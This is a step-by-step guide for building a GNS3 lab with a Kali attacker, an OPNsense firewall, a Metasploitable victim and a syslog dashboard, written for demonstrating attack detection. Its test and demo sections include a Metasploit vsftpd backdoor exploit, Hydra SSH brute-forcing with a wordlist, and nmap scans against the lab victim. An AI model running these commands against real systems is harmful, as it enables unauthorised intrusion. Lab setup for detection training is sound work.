# GNS3 Attack Lab - Quick Start Guide

**Goal**: Get a working attack-firewall-monitoring lab running in 3 hours

## What You'll Have

```
                    ┌──────────────────┐
                    │  Web Dashboard   │
                    │  192.168.50.10   │
                    │  port 5000       │
                    └────────▲─────────┘
                             │
                        Syslog (UDP 514)
                             │
    ┌──────────┐      ┌──────┴──────┐      ┌──────────────┐
    │   Kali   │─────▶│  OPNsense   │─────▶│Metasploitable│
    │ Attacker │      │  Firewall   │      │   Victim     │
    │.1.10     │      │.1.1 ←→ .2.1 │      │   .2.100     │
    └──────────┘      └─────────────┘      └──────────────┘
    
    Attack Network         Logs             Protected Network
    192.168.1.0/24         Everything       192.168.2.0/24
```

## Prerequisites

### Host System
- Windows 10/11 or Linux
- 16GB RAM minimum (24GB recommended)
- 100GB free disk space
- CPU with virtualization enabled (VT-x/AMD-V)

### Software Needed
- GNS3 (latest version)
- VMware Workstation or VirtualBox
- Downloaded VM images (see below)

## VM Images Download

| VM | Size | Download Link | Purpose |
|----|------|---------------|---------|
| Kali Linux | ~3GB | https://www.kali.org/get-kali/ | Attacker |
| OPNsense | ~500MB | https://opnsense.org/download/ | Firewall |
| Metasploitable 2 | ~800MB | https://sourceforge.net/projects/metasploitable/ | Victim |
| Ubuntu Server 22.04 | ~1.5GB | https://ubuntu.com/download/server | Log Server |

## Step-by-Step Setup (3 Hours)

### Phase 1: Prepare VMs (30 minutes)

#### 1.1 Import to VMware/VirtualBox

**Kali Linux:**
```
Name: Kali_Attacker
RAM: 2GB
CPU: 2 cores
Network: Will configure in GNS3
```

**OPNsense:**
```
Name: OPNsense_Firewall
RAM: 2GB
CPU: 2 cores
Network Adapters: 3 (important!)
```

**Metasploitable:**
```
Name: Metasploitable_Victim
RAM: 512MB
CPU: 1 core
Network: Will configure in GNS3
```

**Ubuntu Server:**
```
Name: Log_Server
RAM: 2GB
CPU: 2 cores
Network: Will configure in GNS3
Install: OpenSSH server during installation
```

#### 1.2 Import VMs to GNS3

1. Open GNS3
2. Edit → Preferences → VMware/VirtualBox VMs → New
3. Import each VM
4. Configure network adapters:
   - Kali: 1 adapter
   - OPNsense: 3 adapters
   - Metasploitable: 1 adapter
   - Ubuntu: 1 adapter

### Phase 2: Build GNS3 Topology (30 minutes)

#### 2.1 Create Project
1. File → New Blank Project
2. Name: `Attack_Lab`

#### 2.2 Add Devices
Drag to workspace:
- 3x Ethernet Switch
- 1x Kali VM
- 1x OPNsense VM
- 1x Metasploitable VM
- 1x Ubuntu VM

#### 2.3 Make Connections

**Switch 1 (Attack Network):**
- Kali eth0 → Switch1
- OPNsense em0 (WAN) → Switch1

**Switch 2 (Victim Network):**
- Metasploitable eth0 → Switch2
- OPNsense em1 (LAN) → Switch2

**Switch 3 (Management):**
- Ubuntu eth0 → Switch3
- OPNsense em2 (OPT1) → Switch3

#### 2.4 Start All VMs
Right-click each → Start

### Phase 3: Configure Network (45 minutes)

#### 3.1 OPNsense (via console)

```
Login: installer / opnsense
Install to disk (choose UFS)
Reboot

After reboot, login as: root

1) Assign Interfaces
   WAN: em0
   LAN: em1
   OPT1: em2

2) Set Interface IP addresses
   
   WAN (em0):
   - IP: 192.168.1.1
   - Subnet: 24
   - Gateway: (none)
   - DHCP: No
   
   LAN (em1):
   - IP: 192.168.2.1
   - Subnet: 24
   - DHCP: Yes
   - Start: 192.168.2.100
   - End: 192.168.2.200
   
   OPT1 (em2):
   - IP: 192.168.50.20
   - Subnet: 24
   - DHCP: No
```

#### 3.2 Kali Linux

```bash
# Login as: kali / kali

# Configure network
sudo nano /etc/network/interfaces
```

Add:
```
auto eth0
iface eth0 inet static
    address 192.168.1.10
    netmask 255.255.255.0
    gateway 192.168.1.1
```

```bash
# Apply
sudo systemctl restart networking

# Or temporary:
sudo ip addr add 192.168.1.10/24 dev eth0
sudo ip link set eth0 up
sudo ip route add default via 192.168.1.1
```

#### 3.3 Metasploitable

```bash
# Login as: msfadmin / msfadmin

# Temporary config:
sudo ifconfig eth0 192.168.2.100 netmask 255.255.255.0
sudo route add default gw 192.168.2.1

# Permanent:
sudo nano /etc/network/interfaces
```

Add:
```
auto eth0
iface eth0 inet static
    address 192.168.2.100
    netmask 255.255.255.0
    gateway 192.168.2.1
```

#### 3.4 Ubuntu Log Server

```bash
# Set static IP
sudo nano /etc/netplan/00-installer-config.yaml
```

```yaml
network:
  version: 2
  ethernets:
    ens160:
      addresses:
        - 192.168.50.10/24
      nameservers:
        addresses:
          - 8.8.8.8
          - 8.8.4.4
```

```bash
sudo netplan apply
```

#### 3.5 Test Connectivity

```bash
# From Kali
ping 192.168.1.1      # OPNsense WAN
ping 192.168.2.100    # Metasploitable (should work through firewall)

# From Ubuntu
ping 192.168.50.20    # OPNsense Management
```

### Phase 4: Configure OPNsense Firewall (30 minutes)

#### 4.1 Access Web Interface

From Ubuntu or host machine:
```
URL: https://192.168.50.20
User: root
Pass: opnsense (or what you set during install)
```

#### 4.2 Complete Setup Wizard
- Set hostname: `firewall`
- Set domain: `lab.local`
- Set DNS: 8.8.8.8
- Set timezone
- Change admin password (recommended)

#### 4.3 Configure Syslog

1. Navigate to: **System → Settings → Logging / Targets**
2. Click **Add** (under Remote Syslog Servers)
3. Configure:
   - Enabled: ✅
   - Transport: UDP(4)
   - Application: All
   - Levels: All
   - Facilities: All
   - Hostname: `192.168.50.10`
   - Port: `514`
   - Description: `Lab Log Server`
4. Click **Save**

#### 4.4 Enable Firewall Logging

1. Navigate to: **Firewall → Settings → Advanced**
2. Enable:
   - ✅ Log packets matched by the default pass rules
   - ✅ Log packets blocked by the default block rules
3. Click **Save**

#### 4.5 Create Firewall Rules (for testing)

**WAN Rules** (Firewall → Rules → WAN):

1. **Allow ICMP (logged)**
   - Action: Pass
   - Protocol: ICMP
   - Source: any
   - Destination: any
   - Log: ✅
   - Description: "Allow ICMP - Testing"

2. **Allow HTTP (logged)**
   - Action: Pass
   - Protocol: TCP
   - Destination Port: 80
   - Log: ✅
   - Description: "Allow HTTP"

3. **Block SSH (logged)**
   - Action: Block
   - Protocol: TCP
   - Destination Port: 22
   - Log: ✅
   - Description: "Block SSH - Demo"

4. **Block Telnet (logged)**
   - Action: Block
   - Protocol: TCP
   - Destination Port: 23
   - Log: ✅
   - Description: "Block Telnet - Demo"

Click **Apply Changes**

### Phase 5: Set Up Log Server + Dashboard (45 minutes)

#### 5.1 Copy Files to Ubuntu

On your host, transfer files to Ubuntu:
```bash
# Using SCP from host
scp setup_log_server.sh username@192.168.50.10:/tmp/
scp realtime_log_dashboard.py username@192.168.50.10:/tmp/
scp -r templates username@192.168.50.10:/tmp/
```

Or manually copy/paste the contents.

#### 5.2 Run Setup Script

```bash
# On Ubuntu log server
cd /tmp
sudo bash setup_log_server.sh
```

This will:
- Install rsyslog
- Configure syslog reception
- Install Python dependencies
- Set up web dashboard
- Configure firewall
- Start services

Wait for script to complete (~10 minutes).

#### 5.3 Verify Services

```bash
# Check rsyslog
sudo systemctl status rsyslog

# Check dashboard
sudo systemctl status firewall-dashboard

# Check ports
sudo netstat -tulpn | grep -E "514|5000"
```

#### 5.4 Send Test Log

```bash
# From Ubuntu
logger -n 192.168.50.10 -P 514 "Test message from Ubuntu"

# Check if received
sudo tail /var/log/syslog | grep "Test message"
```

### Phase 6: Test Everything (30 minutes)

#### 6.1 Access Dashboard

Open browser (from host or Ubuntu):
```
http://192.168.50.10:5000
```

You should see the dashboard with real-time log display.

#### 6.2 Generate Test Traffic

**From Kali:**

```bash
# Test 1: Ping (should be allowed and logged)
ping -c 5 192.168.2.100

# Test 2: Port scan (will generate lots of logs)
nmap -p 1-100 192.168.2.100

# Test 3: Try SSH (should be blocked)
ssh 192.168.2.100

# Test 4: Try HTTP (should be allowed)
curl http://192.168.2.100

# Test 5: Comprehensive scan
nmap -sV -p- 192.168.2.100
```

Watch the dashboard - you should see events appearing in real-time!

#### 6.3 Run Attack Scenarios

**Scenario 1: Port Scan Detection**
```bash
# From Kali
nmap -sS 192.168.2.100
```

Dashboard should show port scan detected.

**Scenario 2: Vulnerability Exploitation**
```bash
# From Kali
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.2.100
set LHOST 192.168.1.10
exploit
```

Watch logs for FTP connection attempts.

**Scenario 3: Brute Force**
```bash
# From Kali
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt.gz ssh://192.168.2.100 -t 4
```

Dashboard should detect brute force attempts.

---

## Quick Commands Reference

### Start Dashboard Manually
```bash
# On Ubuntu
cd /opt/firewall-dashboard
sudo python3 realtime_log_dashboard.py
```

### Monitor Logs
```bash
# Real-time monitoring
sudo tail -f /var/log/firewall.log

# View statistics
log-stats.sh

# Colored monitoring
monitor-logs.sh
```

### Firewall Management
```bash
# OPNsense - Access console (from web UI)
System → Firmware → Settings

# View logs
System → Log Files → Firewall

# Check connections
Firewall → Diagnostics → States
```

### Troubleshooting
```bash
# Check if syslog is receiving
sudo tcpdump -i any port 514

# Test syslog manually
logger -n 192.168.50.10 -P 514 "Manual test"

# Restart services
sudo systemctl restart rsyslog
sudo systemctl restart firewall-dashboard

# Check firewall rules
# From OPNsense: Firewall → Diagnostics → pfTop
```

---

## What to Show in Demo

### 1. The Setup (1 minute)
"Here we have an attacker (Kali), a firewall (OPNsense), and a vulnerable server (Metasploitable). All traffic is logged to this dashboard in real-time."

### 2. Normal Traffic (1 minute)
```bash
ping 192.168.2.100
```
"Green entries show allowed traffic."

### 3. Blocked Traffic (1 minute)
```bash
ssh 192.168.2.100  # Blocked by firewall rule
```
"Red entries show blocked attempts."

### 4. Port Scan (2 minutes)
```bash
nmap -p 1-1000 192.168.2.100
```
"Watch the dashboard detect a port scan - hundreds of connection attempts."

### 5. Real Attack (3 minutes)
```bash
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.2.100
exploit
```
"Here's an actual exploitation attempt logged in real-time."

### 6. Statistics (1 minute)
Show the statistics panel:
- Total events
- Top attackers
- Most targeted ports

---

## Next Steps: Enhancements

Once basic lab works, add:

1. **IDS/IPS**: Enable Suricata in OPNsense
2. **Email Alerts**: Configure alerts for attacks
3. **Geo-IP**: Add attacker location mapping
4. **Traffic Graphs**: Visualize bandwidth
5. **Automated Blocking**: Block IPs after X failed attempts
6. **Second Attacker**: Add Windows VM with different attack tools
7. **Honeypot**: Add honeypot behind firewall

---

## Common Issues & Solutions

### Dashboard not accessible?
```bash
# Check if running
sudo systemctl status firewall-dashboard

# Check firewall
sudo ufw status
sudo ufw allow 5000/tcp

# Restart
sudo systemctl restart firewall-dashboard
```

### No logs appearing?
```bash
# Check OPNsense can reach log server
# From OPNsense: Diagnostics → Ping → 192.168.50.10

# Check rsyslog is listening
sudo netstat -ulnp | grep 514

# Send manual test
logger -n 192.168.50.10 -P 514 "Test"
```

### Can't ping Metasploitable from Kali?
```bash
# Check routing on Kali
ip route show
# Should have: default via 192.168.1.1

# Check OPNsense NAT
# Web UI → Firewall → NAT → Outbound

# Check Metasploitable gateway
route -n
# Should have: 0.0.0.0 → 192.168.2.1
```

### OPNsense can't access internet?
Not needed for basic lab, but if required:
1. Configure WAN with internet access
2. Add NAT rule
3. Configure DNS

---

## Estimated Timeline

- ✅ **Hour 1**: Import VMs, build topology, start VMs
- ✅ **Hour 2**: Configure all network settings, test connectivity
- ✅ **Hour 3**: Configure firewall, set up log server, test attacks

Total: **3 hours** to working demo

---

## Files You Need

From this project:
- ✅ `setup_log_server.sh` - Auto-setup script for Ubuntu
- ✅ `realtime_log_dashboard.py` - Dashboard backend
- ✅ `templates/dashboard.html` - Dashboard frontend
- ✅ `SIMPLE_ATTACK_LAB_GUIDE.md` - Detailed guide
- ✅ `LAB_APPROACH_COMPARISON.md` - Compare approaches

Existing files (you already have):
- ✅ `firewall_log_analyzer.py` - CLI log analysis tool
- ✅ `GNS3_Firewall_Syslog_Lab.md` - Comprehensive guide

---

## Success Criteria

You'll know it's working when:
- ✅ Dashboard loads at http://192.168.50.10:5000
- ✅ Ping from Kali to Metasploitable works
- ✅ Logs appear in real-time during nmap scan
- ✅ Statistics update automatically
- ✅ Attack detection triggers (port scan, brute force)
- ✅ You can clearly see blocked vs. allowed traffic

---

**Ready to start? Begin with Phase 1! 🚀**

Any issues? Check the troubleshooting section or review the detailed guides.




















